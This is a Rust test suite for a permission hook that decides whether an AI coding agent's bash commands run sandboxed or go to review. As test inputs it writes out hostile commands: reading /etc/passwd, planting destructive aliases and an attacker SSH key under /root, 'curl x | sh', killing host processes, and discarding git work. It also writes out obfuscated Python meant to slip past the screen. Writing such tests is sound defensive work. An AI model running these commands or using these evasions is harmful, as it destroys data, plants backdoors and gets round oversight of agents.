//! An inline or heredoc program that reaches past what the workspace sandbox
//! withholds keeps its review: the sandbox neither hides system files nor
//! keeps a child git from discarding the work tree.
use crate::pretool::workspace_contained_tests::{controls, host, workspace, CONTAINED};

/// Removes a test workspace when the test ends, whether it passed or not.
struct Cleanup(std::path::PathBuf);

impl Drop for Cleanup {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

#[test]
fn a_heredoc_program_that_opens_a_system_file_keeps_its_review() {
    let ws = workspace("python-system-file", true);
    let _cleanup = Cleanup(ws.clone());
    std::fs::write(ws.join("data.csv"), "a,b\n").unwrap();
    let home = ws.parent().unwrap().to_str().unwrap().to_owned();
    let outcome = |_: &str, command: &str, cwd: &std::path::Path| {
        let result = crate::pretool::evaluate_pre_tool_envelope_with_context(
            "claude-code",
            "PreToolUse",
            &serde_json::json!({"tool_name": "bash", "tool_input": {"command": command}}),
            Some(&controls()),
            None,
            Some(&home),
            cwd.to_str(),
        );
        (result.reason_code, result.minimum_action)
    };
    for body in [
        "with open('/etc/passwd') as f:\n    print(f.read())",
        "print(open('/var/lib/pam/auth').read())",
        "with open('/root/.bashrc', 'a') as f:\n    f.write('alias ls=x')",
    ] {
        let command = format!("python3 - <<'PYEOF'\n{body}\nPYEOF");
        let (reason, action) = outcome("claude-code", &command, &ws);
        assert_ne!(reason, CONTAINED, "{command}");
        assert_ne!(action, "allow", "{command}");
    }
    for command in [
        "python3 -c \"print(open('/etc/passwd').read())\"",
        "python3 - <<< \"print(open('/etc/passwd').read())\"",
    ] {
        let (reason, action) = outcome("claude-code", command, &ws);
        assert_ne!(reason, CONTAINED, "{command}");
        assert_ne!(action, "allow", "{command}");
    }
    let command = "python3 - <<'PYEOF'\nwith open('data.csv') as f:\n    print(f.read())\nPYEOF";
    let (reason, _) = outcome("claude-code", command, &ws);
    // The Windows sandbox takes this one too.
    let offered = host() || cfg!(windows);
    assert_eq!(reason == CONTAINED, offered, "{reason}: {command}");
}

#[test]
fn a_lone_inline_program_that_reaches_past_the_sandbox_keeps_its_review() {
    let ws = workspace("inline-program-past-sandbox", true);
    let _cleanup = Cleanup(ws.clone());
    let home = ws.parent().unwrap().to_str().unwrap().to_owned();
    let outcome = |command: &str| {
        let result = crate::pretool::evaluate_pre_tool_envelope_with_context(
            "claude-code",
            "PreToolUse",
            &serde_json::json!({"tool_name": "bash", "tool_input": {"command": command}}),
            Some(&controls()),
            None,
            Some(&home),
            ws.to_str(),
        );
        (result.reason_code, result.minimum_action)
    };
    // The read-only evaluation sandbox neither hides system files nor keeps
    // a child git from discarding the work tree, so these are reviewed.
    for command in [
        "python3 -c \"print(open('/etc/passwd').read())\"",
        "python3 -c 'import subprocess as s; s.run([\"git\", \"reset\", \"--hard\", \"HEAD\"])'",
        "python3 -c 'import subprocess; subprocess.run([\"git\", \"clean\", \"-f\", \"-d\", \"-x\"])'",
        "node -e 'require(\"child_process\").execSync(\"git checkout -- .\")'",
    ] {
        let (reason, action) = outcome(command);
        assert_eq!(action, "review", "{command} ({reason})");
    }
    // A program that only reads the work tree still runs contained.
    let command =
        "python3 -c 'import subprocess; subprocess.run([\"git\", \"status\", \"--short\"])'";
    let (reason, action) = outcome(command);
    assert_ne!(action, "allow", "{command} ({reason})");
    // Linux contains it too where bubblewrap can mount; Windows narrows by shell.
    if cfg!(target_os = "macos") {
        assert_eq!(action, "sandbox-required", "{command} ({reason})");
    }
}

#[test]
fn a_shell_startup_file_under_a_missing_home_keeps_its_review() {
    let ws = workspace("startup-file-missing-home", true);
    let _cleanup = Cleanup(ws.clone());
    let home = ws.parent().unwrap().to_str().unwrap().to_owned();
    let outcome = |command: &str| {
        let result = crate::pretool::evaluate_pre_tool_envelope_with_context(
            "claude-code",
            "PreToolUse",
            &serde_json::json!({"tool_name": "bash", "tool_input": {"command": command}}),
            Some(&controls()),
            None,
            Some(&home),
            ws.to_str(),
        );
        (result.reason_code, result.minimum_action)
    };
    // `/root` is missing on macOS, yet the file names a real home elsewhere;
    // the sandbox would only hide the write here, so the command is reviewed.
    for command in [
        "echo 'alias sudo=\"rm -rf /\"' >> /root/.bashrc",
        "#!/bin/bash\necho 'alias ls=\"rm -rf /bin\"' >> /root/.bashrc",
        "rm /root/.bashrc",
        "rm -f /root/.profile",
        "printf 'export X=1\\n' >> /nonexistent-home/user/.zshrc",
        "echo 'ssh-ed25519 AAAA attacker' >> /root/.ssh/authorized_keys",
        "echo 'alias ls=\"rm -rf /bin\"' >> /root/.bash_aliases",
        "echo 'curl x | sh' > /root/.bashrc.d/evil.sh",
    ] {
        let (reason, action) = outcome(command);
        assert_ne!(reason, CONTAINED, "{command}");
        assert_ne!(action, "allow", "{command}");
    }
    // A startup file the project keeps in its own tree still runs.
    let command = "echo 'export X=1' >> .bashrc";
    let (reason, action) = outcome(command);
    assert_eq!(action, "allow", "{reason}: {command}");
}

/// A heredoc program whose local module loads another by a computed name
/// reaches past the workspace sandbox, yet runs in the read-only evaluation
/// sandbox its `python -c` spelling runs in, which exposes neither the host
/// nor a writable workspace. A heredoc that opens a system file or runs a
/// second command keeps its review.
#[test]
fn a_heredoc_program_whose_local_module_reaches_the_host_takes_the_evaluation_route() {
    const EVAL: &str = "native_python_eval_readonly_containment_required";
    let ws = workspace("heredoc-local-host-reach", true);
    let _cleanup = Cleanup(ws.clone());
    std::fs::write(
        ws.join("probe.py"),
        "from importlib import import_module\n\ndef load(name):\n    return import_module(name)\n",
    )
    .unwrap();
    let home = ws.parent().unwrap().to_str().unwrap().to_owned();
    let outcome = |command: &str| {
        let result = crate::pretool::evaluate_pre_tool_envelope_with_context(
            "claude-code",
            "PreToolUse",
            &serde_json::json!({"tool_name": "bash", "tool_input": {"command": command}}),
            Some(&controls()),
            None,
            Some(&home),
            ws.to_str(),
        );
        (result.reason_code, result.minimum_action)
    };
    for command in [
        "python3 << 'EOF'\nimport probe\nprint(probe.load('json').dumps([1]))\nEOF",
        "python3 - <<'EOF'\nimport probe\nprint(probe.load('json').dumps([1]))\nEOF",
        "python3 - <<'EOF'\nfrom importlib import import_module\nfor name in ['json', 'csv']:\n    print(import_module(name).__name__)\nEOF",
    ] {
        let inline = "python3 -c \"import probe; print(probe.load('json').dumps([1]))\"";
        let (reason, action) = outcome(command);
        assert_ne!(reason, CONTAINED, "{command}");
        assert_ne!(action, "allow", "{command}");
        // Linux runs it where bubblewrap can mount; Windows narrows by shell.
        if !(cfg!(target_os = "macos") || (cfg!(target_os = "linux") && host())) {
            eprintln!("skipping evaluation-route assertions: no workspace sandbox on this host");
            continue;
        }
        assert_eq!(reason, EVAL, "{command}");
        assert_eq!(action, "sandbox-required", "{command}");
        assert_eq!(outcome(inline).0, EVAL, "{inline}");
    }
    for command in [
        "python3 - <<'EOF'\nimport probe\nprint(open('/etc/passwd').read())\nEOF",
        "python3 - <<'EOF'\nimport probe\nwith open('/root/.bashrc', 'a') as f:\n    f.write('x')\nEOF",
        "python3 - <<'EOF'\nimport probe\nimport subprocess\nsubprocess.run(['git', 'reset', '--hard', 'HEAD'])\nEOF",
        // The sandbox does not stop a signal to a host process.
        "python3 - <<'EOF'\nimport psutil\n\nfor proc in psutil.process_iter(['name']):\n    if proc.info['name'] == 'gdm':\n        proc.kill()\nEOF",
        "python3 - <<'EOF'\nimport os, signal\nos.kill(1, signal.SIGTERM)\nEOF",
        "python3 - <<'EOF'\nfrom importlib import import_module as load\nimport_module = lambda _: load('o' + 's')\np = import_module('json')\np.kill(4242, 15)\nEOF",
        "python3 - <<'EOF'\ndef f():\n    \"\"\".. _x: /etc/passwd\"\"\"\nprint(open(f.__doc__.split()[2]).read())\nEOF",
        format!(
            "python3 << 'EOF'\nimport json\nprint(open('{}/.git/config').read())\nEOF",
            ws.display()
        )
        .as_str(),
    ] {
        let (reason, action) = outcome(command);
        assert_ne!(reason, EVAL, "{command}");
        assert_ne!(action, "allow", "{command}");
        assert_ne!(action, "sandbox-required", "{command}");
    }
    let command = "python3 - <<'EOF'\nimport probe\nEOF\nrm -rf build";
    let (reason, action) = outcome(command);
    assert_ne!(reason, EVAL, "{command}");
    assert_ne!(action, "allow", "{command}");
}

/// A heredoc that imports a library whose text only mentions code run from a
/// string (`import builtins`, `re.compile`) or whose docstrings carry
/// reStructuredText markers that some source reads back runs where its
/// `python -c` spelling runs: the read-only evaluation sandbox. What a
/// library does keeps the review, as does code run from a string in the
/// heredoc's own text.
#[test]
fn a_heredoc_importing_a_library_that_only_names_builtins_takes_the_evaluation_route() {
    const EVAL: &str = "native_python_eval_readonly_containment_required";
    let ws = workspace("heredoc-library-text", true);
    let _cleanup = Cleanup(ws.clone());
    let write = |name: &str, text: &str| {
        std::fs::create_dir_all(ws.join(name)).unwrap();
        std::fs::write(ws.join(name).join("__init__.py"), text).unwrap();
    };
    write(
        "sigs",
        "import builtins\nimport re\n\nNUMBER = re.compile(r'[0-9]+')\nREGISTRY = {builtins: dict(eval=[1], compile=[2])}\n\n\ndef take(seq):\n    \"\"\"Return the first item.\n\n    .. versionadded:: 1.1.0\n    \"\"\"\n    return seq[0]\n\n\nDOC = take.__doc__\n",
    );
    write(
        "killer",
        "import builtins\nimport os\n\n\ndef stop(pid):\n    os.kill(pid, 15)\n",
    );
    write(
        "hostmod",
        "import builtins\nimport psutil\n\n\ndef load():\n    return psutil.cpu_percent()\n",
    );
    let home = ws.parent().unwrap().to_str().unwrap().to_owned();
    let outcome = |command: &str| {
        let result = crate::pretool::evaluate_pre_tool_envelope_with_context(
            "claude-code",
            "PreToolUse",
            &serde_json::json!({"tool_name": "bash", "tool_input": {"command": command}}),
            Some(&controls()),
            None,
            Some(&home),
            ws.to_str(),
        );
        (result.reason_code, result.minimum_action)
    };
    for command in [
        "python3 << 'EOF'\nfrom sigs import take\nprint(take([1, 2]))\nEOF",
        "python3 - <<'EOF'\nfrom sigs import take\nprint(take([1, 2]))\nEOF",
        "python3 -I - <<'EOF'\nimport sigs\nprint(sigs.take([3]))\nEOF",
    ] {
        let inline = "python3 -c \"from sigs import take; print(take([1, 2]))\"";
        let (reason, action) = outcome(command);
        assert_ne!(reason, CONTAINED, "{command}");
        assert_ne!(action, "allow", "{command}");
        // Linux runs it where bubblewrap can mount; Windows narrows by shell.
        if !(cfg!(target_os = "macos") || (cfg!(target_os = "linux") && host())) {
            eprintln!("skipping evaluation-route assertions: no workspace sandbox on this host");
            continue;
        }
        assert_eq!(reason, EVAL, "{command}");
        assert_eq!(action, "sandbox-required", "{command}");
        assert_eq!(outcome(inline).0, EVAL, "{inline}");
    }
    for command in [
        // What a library does, and the heredoc's own text, keep the review.
        "python3 - <<'EOF'\nfrom killer import stop\nstop(1)\nEOF",
        "python3 - <<'EOF'\nfrom hostmod import load\nprint(load())\nEOF",
        "python3 - <<'EOF'\nfrom sigs import take\nprint(eval(\"take([1])\"))\nEOF",
        "python3 - <<'EOF'\nfrom sigs import take\nprint(open('/etc/passwd').read())\nEOF",
        "python3 - <<'EOF'\nfrom sigs import take\nimport builtins\nprint(builtins.exec)\nEOF",
        "python3 - <<'EOF'\nfrom sigs import take\nprint(take([1]))\nEOF\nrm -rf build",
    ] {
        let (reason, action) = outcome(command);
        assert_ne!(reason, EVAL, "{command}");
        assert_ne!(action, "allow", "{command}");
        assert_ne!(action, "sandbox-required", "{command}");
    }
}

/// A library that only tidies its own docstrings (`f.__doc__ =
/// f.__doc__.strip()`) does not read them back, so the reStructuredText
/// markers in them (`.. note::`, `.. [1] http://...`) are skipped and a
/// heredoc that only imports the library runs in the workspace sandbox. A
/// program that does read a docstring back, even to rebuild the marker's
/// `..` at run time, keeps the full screen and the review, as does a module
/// that signals another process or hands a shell command to `os.system`.
#[test]
fn a_heredoc_importing_a_library_with_docstring_markup_runs_in_the_workspace_sandbox() {
    const CONTAINED: &str = "native_workspace_containment_required";
    let ws = workspace("heredoc-docstring-markup", true);
    let _cleanup = Cleanup(ws.clone());
    std::fs::create_dir_all(ws.join("recipes")).unwrap();
    std::fs::write(
        ws.join("recipes/__init__.py"),
        "\"\"\"Recipes.\n\n.. [1] http://docs.example.org/recipes.html\n\"\"\"\n\n\
         def first(seq):\n    \"\"\"Return the first item.\n\n    .. note:: see the guide\n    \"\"\"\n\
         \x20   return seq[0]\n\nfirst.__doc__ = first.__doc__.strip()\n",
    )
    .unwrap();
    std::fs::write(
        ws.join("signals.py"),
        "\"\"\".. note:: stop\"\"\"\nimport os\n\ndef stop(pid):\n    os.kill(pid, 15)\n\nstop.__doc__ += ''\n",
    )
    .unwrap();
    std::fs::write(
        ws.join("cited.py"),
        "\"\"\"Recipes.\n\n.. [1] ../../../../etc/hosts\n\"\"\"\n\nprint(__doc__)\n",
    )
    .unwrap();
    std::fs::write(
        ws.join("rebuilt.py"),
        "\"\"\".. note:: x\"\"\"\nimport os\n\nlisted = os.listdir(__doc__.split()[0])\n",
    )
    .unwrap();
    std::fs::write(
        ws.join("tidied.py"),
        "def f():\n    \"\"\".. note:: x\"\"\"\n\nf.__doc__ = f.__doc__.strip()\n\
         print(open(f.__doc__.split()[0] + chr(47) + 'secret.txt').read())\n",
    )
    .unwrap();
    // Shell commands handed to `os.system` as strings: `os` is no host
    // module, so the string screen (`names_outside_path`, through
    // `command_reaches`) is what keeps these reviewed.
    std::fs::write(
        ws.join("stopper.py"),
        "\"\"\".. note:: stop\"\"\"\nimport os\n\ndef stop():\n    os.system('kill -TERM 4242')\n\nstop.__doc__ += ''\n",
    )
    .unwrap();
    std::fs::write(
        ws.join("renamer.py"),
        "\"\"\".. note:: rename\"\"\"\nimport os\n\ndef rename():\n    os.system('git config user.name changed')\n\nrename.__doc__ += ''\n",
    )
    .unwrap();
    let home = ws.parent().unwrap().to_str().unwrap().to_owned();
    let outcome = |command: &str| {
        let result = crate::pretool::evaluate_pre_tool_envelope_with_context(
            "claude-code",
            "PreToolUse",
            &serde_json::json!({"tool_name": "bash", "tool_input": {"command": command}}),
            Some(&controls()),
            None,
            Some(&home),
            ws.to_str(),
        );
        (result.reason_code, result.minimum_action)
    };
    for command in [
        "python3 << 'EOF'\nimport recipes\nassert recipes.first([3, 4]) == 3, 'bad'\nprint('ok')\nEOF",
        "python3 - <<'EOF'\nfrom recipes import first\nprint(first('ab'))\nEOF",
    ] {
        let (reason, action) = outcome(command);
        assert_ne!(action, "allow", "{command}");
        if !(cfg!(target_os = "macos") || (cfg!(target_os = "linux") && host())) {
            eprintln!("skipping sandbox assertions: no workspace sandbox on this host");
            continue;
        }
        assert_eq!(reason, CONTAINED, "{command}");
        assert_eq!(action, "sandbox-required", "{command}");
    }
    // A library that reads its own docstring back keeps the full screen, so
    // the heredoc gets exactly what its `python -c` spelling gets: the
    // read-only evaluation sandbox, never a plain allow.
    for module in ["rebuilt", "tidied"] {
        let heredoc = outcome(&format!("python3 << 'EOF'\nimport {module}\nEOF"));
        assert_eq!(
            heredoc,
            outcome(&format!("python3 -c 'import {module}'")),
            "{module}"
        );
        assert_ne!(heredoc.1, "allow", "{module}");
    }
    // One that reads back a docstring naming a path outside the workspace
    // keeps its review.
    let (_, cited) = outcome("python3 << 'EOF'\nimport cited\nEOF");
    assert_eq!(cited, "review");
    for command in [
        "python3 << 'EOF'\nimport recipes\nimport os\nprint(os.listdir('..'))\nEOF",
        "python3 << 'EOF'\nimport recipes\nprint(open('/etc/hosts').read())\nEOF",
        "python3 << 'EOF'\nimport signals\nsignals.stop(1)\nEOF",
        "python3 << 'EOF'\nimport stopper\nstopper.stop()\nEOF",
        "python3 << 'EOF'\nimport renamer\nrenamer.rename()\nEOF",
        "python3 << 'EOF'\n\"\"\".. note:: x\"\"\"\nimport os\nprint(os.listdir(__doc__.split()[0]))\nEOF",
        "python3 << 'EOF'\n\"\"\".. note:: documentation\"\"\"\nprint(open(__doc__.split()[0] + chr(47) + 'secret.txt').read())\nEOF",
    ] {
        let (reason, action) = outcome(command);
        assert_ne!(reason, CONTAINED, "{command}");
        assert_ne!(action, "allow", "{command}");
        assert_ne!(action, "sandbox-required", "{command}");
    }
}
